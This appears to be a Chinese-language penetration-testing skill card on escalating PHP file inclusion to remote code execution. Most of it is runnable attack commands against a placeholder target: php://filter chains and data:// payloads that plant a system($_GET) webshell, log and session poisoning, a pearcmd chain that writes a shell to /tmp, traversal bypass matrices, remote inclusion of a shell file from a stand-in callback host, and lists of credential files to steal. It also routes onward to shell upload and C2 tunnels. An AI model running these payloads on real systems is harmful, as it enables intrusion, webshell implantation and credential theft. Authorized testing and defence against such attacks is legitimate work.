---
name: lfi-rfi-deep
aliases: ["page参数一换页面就变样", "报include打不开文件", "lang参数是不是能读文件", "想确认这算不算文件包含"]
description: >-
  参数被塞进 include / require / page / tpl / lang / module 时用。触发：`?page=about`、`?lang=zh`、
  `?tpl=home`、`?module=news/list`；报错 `Warning: include(...): failed to open stream`、
  `Fatal error: require(): Failed opening required`；换值后页面**结构**变（导航消失/模板错位）；
  传 `php://filter` 直接回 base64。产出：一条**能执行代码**的包含链（含回显证据），或"只能读不能执行"。
group: file
chain_stage: ② 互联网资产权限·包含执行
absorbed:
  - lfi-rfi-exploit / path-traversal-lfi（PHP 伪协议段）
  - php-session-splice-rce / php-session-handler-gap-rce / pearcmd-lfi
version: 1.0.0
---
# 文件包含到 RCE（filter 链 / 投毒 / pearcmd / proc / alias）

## 一、触发信号
- 参数名命中：`page` `file` `include` `inc` `tpl` `template` `view` `module` `lang` `theme` `dir` `class`。
- 报错带 include 语义：`failed to open stream: No such file or directory`、`Failed opening required`。
- 换参数值后页面**结构**变化（页头页脚还在、主体空/错位），说明主模板被包含进来。
- 传 `php://filter/convert.base64-encode/resource=index` 回一长串 base64 而不是 500 —— 这就是入口。
- 站点是 PHP（`X-Powered-By: PHP`、`.php` 后缀、`PHPSESSID`），且允许 `?page=` 这种模板参数。

## 二、判据

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `lfi-confirmed` | 包含**产生代码执行回显**：`?page=data://text/plain,<?php echo 49;?>` 回 `49`；或日志/session 投毒后同参数回 `49`+`uid=`；或 `php://filter` 链写入的命令回显 | 完整 payload + 回显原文 + 首次 200 请求 |
| `lfi-readonly` | 包含成立（读到 `/etc/passwd` 或源码 base64），但 `allow_url_include=Off`、`data://`/`php://input` 被禁、日志与 session 路径都不可读 | 只记"能读"，附 phpinfo 或报错证明哪个开关关的 |
| `lfi-hint` | 报错透出 include 的绝对路径、或 `?page=AAAA` 与 `?page=index` 状态码/字节数有稳定差异 | 记两组对比与报错原文 |
| `false-positive` | `?page=` 只是白名单映射表的键（`about→pages/about.php`）；或 `root:x:` 来自静态模板；或 SPA 把任意 page 值都渲染成同一页 | 写清"参数不进 include"的证据（改值无差异 / body hash 相同） |

硬门槛：`lfi-confirmed` 必须拿到**我方代码的输出**（`echo` 的常量或命令回显）；只读到文件按 `lfi-readonly` 记。

## 三、命令
### 3.1 三秒判 LFI（白名单 vs 真包含）
```bash
for v in "index" "AAAA" "../../../../etc/passwd" "/etc/passwd" "php://filter/convert.base64-encode/resource=index"; do
  printf '%-52s ' "$v"
  curl -sk -o /tmp/l -w '%{http_code} %{size_download} ' -G "<TARGET>/" --data-urlencode "page=$v"
  md5sum /tmp/l | cut -c1-12; head -c 60 /tmp/l | tr -d '\n'; echo
done
```

### 3.2 `php://filter` 读源码（先把逻辑拿到手）
```bash
curl -sk "<TARGET>/?page=php://filter/convert.base64-encode/resource=index.php" | tr -d '\n' | base64 -d > index.src
curl -sk "<TARGET>/?page=php://filter/convert.base64-encode/resource=../config/database.php" | tr -d '\n' | base64 -d
head -40 index.src | grep -nE 'include|require|_GET|_POST|curl_exec|system|password'
```
编码组合可直接拼：`php://filter/convert.base64-encode|convert.base64-encode/resource=x`（双 base64 绕过内容检查）、`convert.iconv.UTF-8.UTF-16/resource=x`（读二进制不乱码）、`string.strip_tags`（去标签）。

### 3.3 `php://filter` iconv 链 = 不落文件直接 RCE
`php://filter` 的 `convert.iconv.*` 能把"任意字节"构造成文件内容，绕过 `allow_url_include=Off`：
```bash
# 生成链（synacktiv/php_filter_chain_generator）
git clone --depth 1 https://github.com/synacktiv/php_filter_chain_generator /tmp/pfcg
python3 /tmp/pfcg/php_filter_chain_generator.py --chain '<?php echo 49;system($_GET[0]);?>' | tail -1 > chain.txt
curl -sk -G "<TARGET>/" --data-urlencode page@chain.txt | head -c 200                    # 判据：body 出现 49
curl -sk -G "<TARGET>/" --data-urlencode page@chain.txt --data-urlencode "0=id" | grep -o 'uid=[0-9]*(.*)'
```
链很长（几 KB），务必用 `--data-urlencode page@chain.txt`（**从文件读**，不二次编码）；nginx 默认 8 KB 请求行够用，链太长就换 `--chain` 里更短的 payload。

### 3.4 伪协议全家桶（按 `allow_url_include` / 扩展逐个试）
| 协议 | payload | 前提 |
|---|---|---|
| `data://` | `?page=data://text/plain,<?php echo 49;?>` | `allow_url_include=On` |
| `data://` base64 | `?page=data://text/plain;base64,PD9waHAgZWNobyA0OTs/Pg==` | 同上，绕关键字 |
| `php://input` | POST body 放 PHP，`?page=php://input` | 同上 |
| `php://filter` | 见 §3.3 | 不需要开关 |
| `expect://` | `?page=expect://id` | `expect` 扩展 |
| `phar://` | `?page=phar:///tmp/a.phar/x.php` | 能先落一个 phar（传图/上传） |
| `zip://` | `?page=zip:///tmp/a.zip%23x.php` | 能落 zip |
| `compress.zlib://` | `?page=compress.zlib:///tmp/a.gz` | zlib 扩展 |

```bash
printf '<?php echo 49;system($_GET[0]);?>' | base64          # 自己算 base64 用
curl -sk "<TARGET>/?page=data://text/plain;base64,PD9waHAgZWNobyA0OTtzeXN0ZW0oJF9HRVRbMF0pOz8+"
curl -sk "<TARGET>/?page=data://text/plain;base64,PD9waHAgZWNobyA0OTtzeXN0ZW0oJF9HRVRbMF0pOz8+&0=id"
curl -sk -X POST "<TARGET>/?page=php://input" --data-binary '<?php echo 49;system("id");?>'
```

### 3.5 日志投毒（最稳的落点：UA 原样入日志）
```bash
UA='<?php echo "TGS".(7*7);system($_GET[0]);?>'
curl -sk -A "$UA" "<TARGET>/nonexist_$RANDOM" -o /dev/null          # Apache/nginx access.log 均原样记 UA
curl -sk -A "$UA" "<TARGET>/<?php echo 49;?>" -o /dev/null          # nginx error.log 记原始 URI
for L in /var/log/apache2/access.log /var/log/httpd/access_log /var/log/nginx/access.log \
         /var/log/nginx/error.log /usr/local/nginx/logs/access.log /var/log/httpd/error_log; do
  printf '%-38s ' "$L"
  curl -sk -o /tmp/g -w '%{http_code} %{size_download} ' "<TARGET>/?page=$L"; grep -ac 'TGS' /tmp/g
done
curl -sk "<TARGET>/?page=/var/log/apache2/access.log&0=id" | grep -o 'uid=[0-9]*(.*)'
```
日志被 HTML 转义（`&lt;?php`）时不执行：改投 `error.log`（URI 原样）或换 session 投毒（§3.6）。

### 3.6 session 投毒
```bash
SID=$(curl -sk -i "<TARGET>/login.php" | sed -n 's/.*PHPSESSID=\([^;]*\).*/\1/p' | head -1)
curl -sk -X POST "<TARGET>/login.php" -b "PHPSESSID=$SID" \
  --data-urlencode 'user=<?php echo "TGS".(7*7);system($_GET[0]);?>' -d 'pass=x'
for P in /var/lib/php/sessions /var/lib/php5 /var/lib/php/session /tmp /var/tmp; do
  printf '%-26s ' "$P"; curl -sk -o /tmp/s -w '%{http_code} %{size_download} ' "<TARGET>/?page=$P/sess_$SID"
  grep -ac TGS /tmp/s
done
curl -sk "<TARGET>/?page=/var/lib/php/sessions/sess_$SID&0=id" | grep -o 'uid=[0-9]*(.*)'
```
前提：某处把**用户输入原样写进 session**（登录名、昵称、购物车、搜索历史、验证码错误回显）；`session.save_path` 可从 §3.2 读到的 phpinfo/配置确认。

### 3.7 pearcmd.php（`register_argc_argv=On` 时的写文件型 RCE）
```bash
# 用 PHP 的 argv 解析把 PEAR 的 config-create 当命令跑，把 PHP 写进 /tmp
curl -sk -G "<TARGET>/" \
  --data-urlencode "+config-create+/" \
  --data-urlencode "file=/usr/local/lib/php/pearcmd.php" \
  --data-urlencode "/<?=eval(\$_POST[1]);?>+/tmp/tgs.php" -o /dev/null
curl -sk -X POST "<TARGET>/../../../../tmp/tgs.php" -d '1=echo 49;system("id");'     # 判据：49 + uid=
# pearcmd.php 常见路径：/usr/local/lib/php/pearcmd.php /usr/share/php/pearcmd.php /usr/lib/php/pearcmd.php
```
`register_argc_argv=Off` 时整条链不成立（`php -i | grep register_argc_argv` 或读 phpinfo 确认），改走 §3.3 或 §3.5。

### 3.8 `/proc/self/*` 家族
```bash
for p in /proc/self/environ /proc/self/cmdline /proc/self/status /proc/self/mountinfo \
         /proc/self/cwd/index.php /proc/self/root/etc/passwd /proc/net/tcp /proc/kcore \
         /proc/self/fd/0 /proc/self/fd/1 /proc/self/fd/2 /proc/self/fd/8 ; do
  printf '%-30s ' "$p"
  curl -sk -o /tmp/p -w '%{http_code} %{size_download} ' "<TARGET>/?page=$p"
  head -c 60 /tmp/p | tr -d '\0' | tr '\n' ' '; echo
done
```
用途：`cmdline` 给启动命令与 jar 路径、`mountinfo` 给挂载与容器卷（判断是不是容器、宿主机路径）、`net/tcp` 给内网地址（解法见 `path-traversal-read` §3.7）、`fd/*` 在包含时可能踩到已打开的日志/上传句柄。

### 3.9 Nginx alias 穿越（RCE 版：把日志或临时文件当 PHP 包含）
```bash
curl -sk --path-as-is "<TARGET>/static../conf/nginx.conf" | head -30          # alias 拼接越界
curl -sk --path-as-is "<TARGET>/static../app/.env"
curl -sk --path-as-is "<TARGET>/img/..%2f..%2f..%2fetc%2fpasswd"
# 判据：拿到 nginx.conf 即知 alias 拼法 → 直接定位可执行的 include 目标目录
```
成立条件：`location /static { alias /home/www/static/; }`，location 与 alias 结尾斜线不匹配，`/static../` → `/home/www/static/../`。

### 补充：hunt-lfi 的可执行细节

**盲 LFI 的判据纪律（本卡 §2 的补充，专治「误判成读到了」）**

- **报错回显路径 ≠ 读到文件**：`failed to open '/var/www/../../etc/passwd'` 只是路径格式化器的输出，说明输入进了 include 参数，不说明文件被读。
- 真读取必须看到**文件内容**（`/etc/passwd` 里出现字面 `root:x:0:0:root:/root:`），且与已知不存在的路径（`/etc/passwd_<rand>`）有稳定差异；再补第三个已知存在的路径排除巧合。
- 源码读取必须 `base64` 解出来是合法 PHP（乱码/空 = 没读到）；`php://filter/read=string.rot13/resource=config.php` 是另一种可读形态。

**遍历编码矩阵（一条条试，别只试 `../../../`）**

```text
?file=....//....//....//etc/passwd          # 服务端剥一次 ../ → 还原成 ../
?file=..%2f..%2f..%2fetc%2fpasswd           # 单次 URL 编码
?file=..%252f..%252f..%252fetc%252fpasswd   # 双编码（服务端解两次）
?file=%2e%2e%2f%2e%2e%2fetc%2fpasswd        # 点也编码
?file=....\/....\/etc\/passwd               # 混斜杠
?file=/etc/passwd%00.png                    # 空字节，仅 PHP < 5.3.4
?file=%c0%ae%c0%ae%2fetc%2fpasswd           # UTF-8 overlong（老服务器）
?file=..\..\..\windows\win.ini              # Windows
?file=..%5c..%5c..%5cwindows%5cwin.ini
```

**追加后缀的截断绕法**：应用把 `?file=$x.".php"` 拼上去时，用 `?` 或 `#` 截断——`?file=http://<COLLAB>/shell.txt?`、`?file=../../etc/passwd%00`（老 PHP）。

**RFI 不需要 RCE 也能确认**：把 `?file=` 指向 Collaborator 的 HTTP URL，**收到回调（源 IP 是目标）= 服务端真的远程取文件 → RFI 成立**，即使 `allow_url_include` 让执行失败；没有回调就不要写 RFI。

```bash
?file=http://<COLLAB>/shell.txt      # 内含 <?php system($_GET['c']); ?>
?file=https://<COLLAB>/shell.txt?
?file=ftp://<COLLAB>/shell.txt
```

**Apache 版本面（一行版本号就能定级）**：CVE-2021-41773（2.4.49，归一化路径里的 `%2e` → 读文件，开 `mod_cgi` 则 RCE）、CVE-2021-42013（2.4.50，双编码 `%%32%65` 绕过不完整修复）。

**高价值读取清单（本卡 §3.2 之外）**：`/run/secrets/*`（容器/K8s 挂载的凭据）、`~/.docker/config.json`（registry 认证）、`~/.aws/credentials`、`app/config/parameters.yml`（Symfony，常含 DB 口令）、`.git/config`、`composer.json`；Windows：`C:\Windows\System32\inetsrv\config\applicationHost.config`（IIS 全站配置与物理路径）、`C:\inetpub\wwwroot\web.config`。

**工具**：`gf lfi` 从 URL 清单筛候选参数、`wfuzz --hh <baseline-len>` 隐去基线长度、`dotdotpwn -m http -h <TARGET> -o unix` 跑遍历矩阵；Burp Intruder 跑上面的 bypass 表，Collaborator 判盲读与 RFI。

**与「路径穿越」的分界**：`/download?path=../../../etc/passwd` 返回 200 但没有文件内容 = **穿越（读盘路径）**，不是包含；包含的判据是「内容被**解析/执行**」（PHP 源码被吞、或我方 `echo` 出常量）。两类结论不要混写。

## 四、升级路径
| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| `data://` 或 filter 链回显 `49` | 落正式马（上传器/写盘）→ 建隧道 | `upload-getshell` → `tunnel-c2` |
| 读到源码与配置 | 找 DB/Redis/OSS 口令、找更多 include 点 | `path-traversal-read` 的 §3.7 |
| 读到 `.env` 里的云 AK | 对象存储与云控制面 | `object-storage-unauth`、`cloud-k8s` |
| 只能读、不能执行 | 换 primitives：写盘 or 上传 | `arbitrary-write-to-rce`、`upload-getshell` |
| 包含可控但日志/session 都不可读 | 试 `phar://`（需先落文件）与 `zip://` | `upload-getshell` |
| alias 穿越拿到配置 | 定位站根 → 写盘或上传 | `arbitrary-write-to-rce` |

## 五、常见假阴性
1. **没试 `php://filter` 就判死**：很多目标 `allow_url_include=Off` 却照样带 `php://filter`，`data://` 失败不代表包含失败。
2. **拿 `?page=/proc/self/environ` 判"头不可控"**：PHP-FPM 下 headers 不进 environ（那是 CGI/Apache+php-cgi 的行为），FPM 只剩 `env[...]`；改投日志 UA 或 session。
3. **日志投毒后不执行就放弃**：payload 被 HTML 转义（`&lt;`）或日志按天分文件（`access.log-20260512`）；换 `error.log`、换当天文件、或直接把 payload 用 `<?=` 短标签再试。
4. **`data://` 回 500 就判不支持**：可能只是 payload 里的 `+` 被表单语义转成空格；改 `--data-urlencode` 或 base64 形态。
5. **pearcmd 打不通就以为没戏**：`register_argc_argv` 常是 Off，或 pearcmd.php 不在那三个路径；读源码/phpinfo 确认真实路径后再试，不行就转 filter 链。
6. **include 到的页同 body hash 就判无洞**：`?page=index` 与 `?page=about` 本来就不同；要拿**已知存在**与**随机不存在**两个值比，差异才是证据。

## 六、清理与留痕
- 记全链：参数名、包含 payload（原样，含 `--data-urlencode` 后的形态）、回显原文、读到的文件路径与大小。
- 收工删：`/tmp/*.php` 与 `tgs*` 文件、投毒进 session 的那条记录、上传过的 phar/zip、filter 链生成器落地物。
- 日志投毒会留下痕迹（UA / URI 里有 payload）：在报告里写明污染了哪个日志文件与时间窗，不做删除（删日志本身是破坏证据）。

## 七、与相邻卡的分工
本卡是**包含执行**侧：`php://filter` 链、日志/session 投毒、pearcmd、`/proc/self/*` 读取与包含、Nginx alias 的利用段。纯"读文件不执行"（下载参数、穿越编码矩阵、WEB-INF/classes 清单）= `path-traversal-read`；上传点落地 = `upload-getshell`；写任意路径 = `arbitrary-write-to-rce`。
